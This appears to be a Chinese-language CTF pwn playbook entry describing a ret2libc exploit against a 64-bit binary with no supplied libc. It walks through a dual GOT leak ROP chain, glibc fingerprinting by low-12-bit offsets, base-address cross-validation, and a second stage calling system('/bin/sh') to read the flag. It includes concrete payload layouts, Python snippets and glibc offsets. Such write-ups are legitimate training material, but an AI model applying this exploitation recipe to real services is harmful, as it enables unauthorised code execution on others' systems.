---
id: ret2libc-dual-got-leak-libc-fingerprint
name: 无 libc 文件的 ret2libc：双 GOT 泄露低 12 位定版 + 页对齐交叉验证
description: 未给 libc 时用一次 read 泄露两个 GOT 项，按低 12 位查 libc 数据库定版，用两个 base 相等且页对齐做自校验，避免套用同系列错误构建的偏移
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-07
---

# 无 libc 文件的 ret2libc：双 GOT 泄露低 12 位定版 + 页对齐交叉验证

## 触发信号
- 64 位 ELF：`PIE: No`、`Canary: No`、`NX: enabled`、`Partial RELRO`，`strings` 出现 "Can u return to libc ?" 之类明示 ret2libc 的文案，但**附件里没有 libc.so.6**。
- 溢出点形如 `sub rsp,0x20` + `lea rsi,[rbp-0x20]` + `mov edx,0x64` + `call read@plt`：缓冲区 32 字节、可写 100 字节 → 返回地址偏移 = 0x20 + 8 = 40。
- 团队凭「Ubuntu16 → glibc 2.23」直接套网上 wp 的偏移，结果 `system` 一调就崩（`movaps`/SIGSEGV），或算出的 base 不是页对齐。

## 步骤
1. **先量预算再设计链**：`read` 上限 100 字节，返回地址偏移 40 ⇒ 只剩 60 字节 = 7 个 8 字节槽。所以段1 必须**一次 read 打两个泄露并回跳 vuln**：
   ```
   40 填充 + pop rdi;ret + puts@got + puts@plt
            + pop rdi;ret + read@got + puts@plt
            + vuln            # 回跳，重新获得一次输入机会
   ```
   恰好 40 + 7*8 = 96 ≤ 100。构件地址全部从 `objdump -d` / `nm` 取（无 PIE 固定）：`pop rdi;ret`、裸 `ret`、`puts@plt`、`puts@got`、`read@got`、`vuln`。
2. **解析泄露时注意 puts 的 NUL 截断**：libc 地址形如 `0x00007f....`，`puts` 打到第一个 `\x00` 就停，**只回 6 字节**。必须补两个 `\x00` 再 `int.from_bytes(..., 'little')`：
   ```python
   puts_leak = int.from_bytes(raw6 + b'\x00\x00', 'little')
   ```
   同时 banner 常是多行文本，**按「行内含非可打印字节」判定哪一行是地址**，不要按固定行序取（否则把提示文案当地址）。
3. **用低 12 位做指纹，去 libc 数据库定版**（libc.rip / libc-database 的 `find` 接口），不要背偏移：
   ```
   POST /api/find  {"symbols": {"puts": "690", "read": "250"}}
   ```
   即把两个泄露的 `& 0xfff` 作为符号低 12 位提交，命中唯一构建（本例 glibc 2.23 的 ubuntu10/11 构建：puts=0x6f690、read=0xf7250、system=0x45390、/bin/sh=0x18cd57）。
4. **双泄露交叉验证 base（关键自校验）**：
   ```python
   base1 = puts_leak - puts_off
   base2 = read_leak - read_off
   assert base1 == base2 and base1 % 0x1000 == 0
   ```
   两个独立符号算出的 base 必须**完全相等且页对齐**。任一不成立 ⇒ 定版错了，回步骤 3 换候选，**不要**继续往下打。
5. **段2**：`40 填充 + ret 垫片 + pop rdi + binsh + system + 合法假返回地址`。`ret` 垫片修 `movaps` 的 16 字节栈对齐；假返回地址填 `vuln`（或 `exit`）而不是 `0xdeadbeef`，否则 `system` 返回时父进程 SIGSEGV，在受监控靶机上会连带杀掉刚起的 shell。
6. **一次投递命令**：段2 后直接接 `\ncat /flag; echo SENTINEL\n`，用哨兵确认输出收全。

## 证据
- 段1 回显：三行 banner 后跟两行「含非可打印字节」的 6 字节串，解析得 `puts_leak` 尾 12 位 `0x690`、`read_leak` 尾 12 位 `0x250`，与数据库命中项一致。
- `base1 == base2 == 0x7f...1000`，`base % 0x1000 == 0` 为 True；`system = base + 0x45390`、`binsh = base + 0x18cd57`。
- 段2 回显出现 `/bin/sh: 1: ...: not found`（shell 把残留填充当命令）→ 随后 flag 与哨兵，证明 shell 真实存在。

## 坑
- **同系列不同构建的偏移会差 0x2000**：同为 glibc 2.23，`ubuntu10/11` 与 `ubuntu11.3` 的 `read` 偏移差 0x2000。套错构建时 base 不是页对齐 —— 这正是步骤 4 断言要拦的情况，别把它误判成「偏移算错」去改 padding。
- **只泄露一个符号不够**：单符号只能定到「一族」候选，双符号 + base 相等 + 页对齐三重约束才能唯一确定。
- **puts 只回 6 字节不是泄露失败**：高位补 `\x00` 即可；若按 8 字节硬解会把后续 banner 字节拼进地址。
- **别按行号取 leak**：banner 行数随题目变化，用「含非可打印字节」判定。
- **假返回地址必须是合法地址**：受监控靶机上 `system` 返回垃圾地址会 SIGSEGV 并杀掉整个进程组（含刚 spawn 的 shell）。
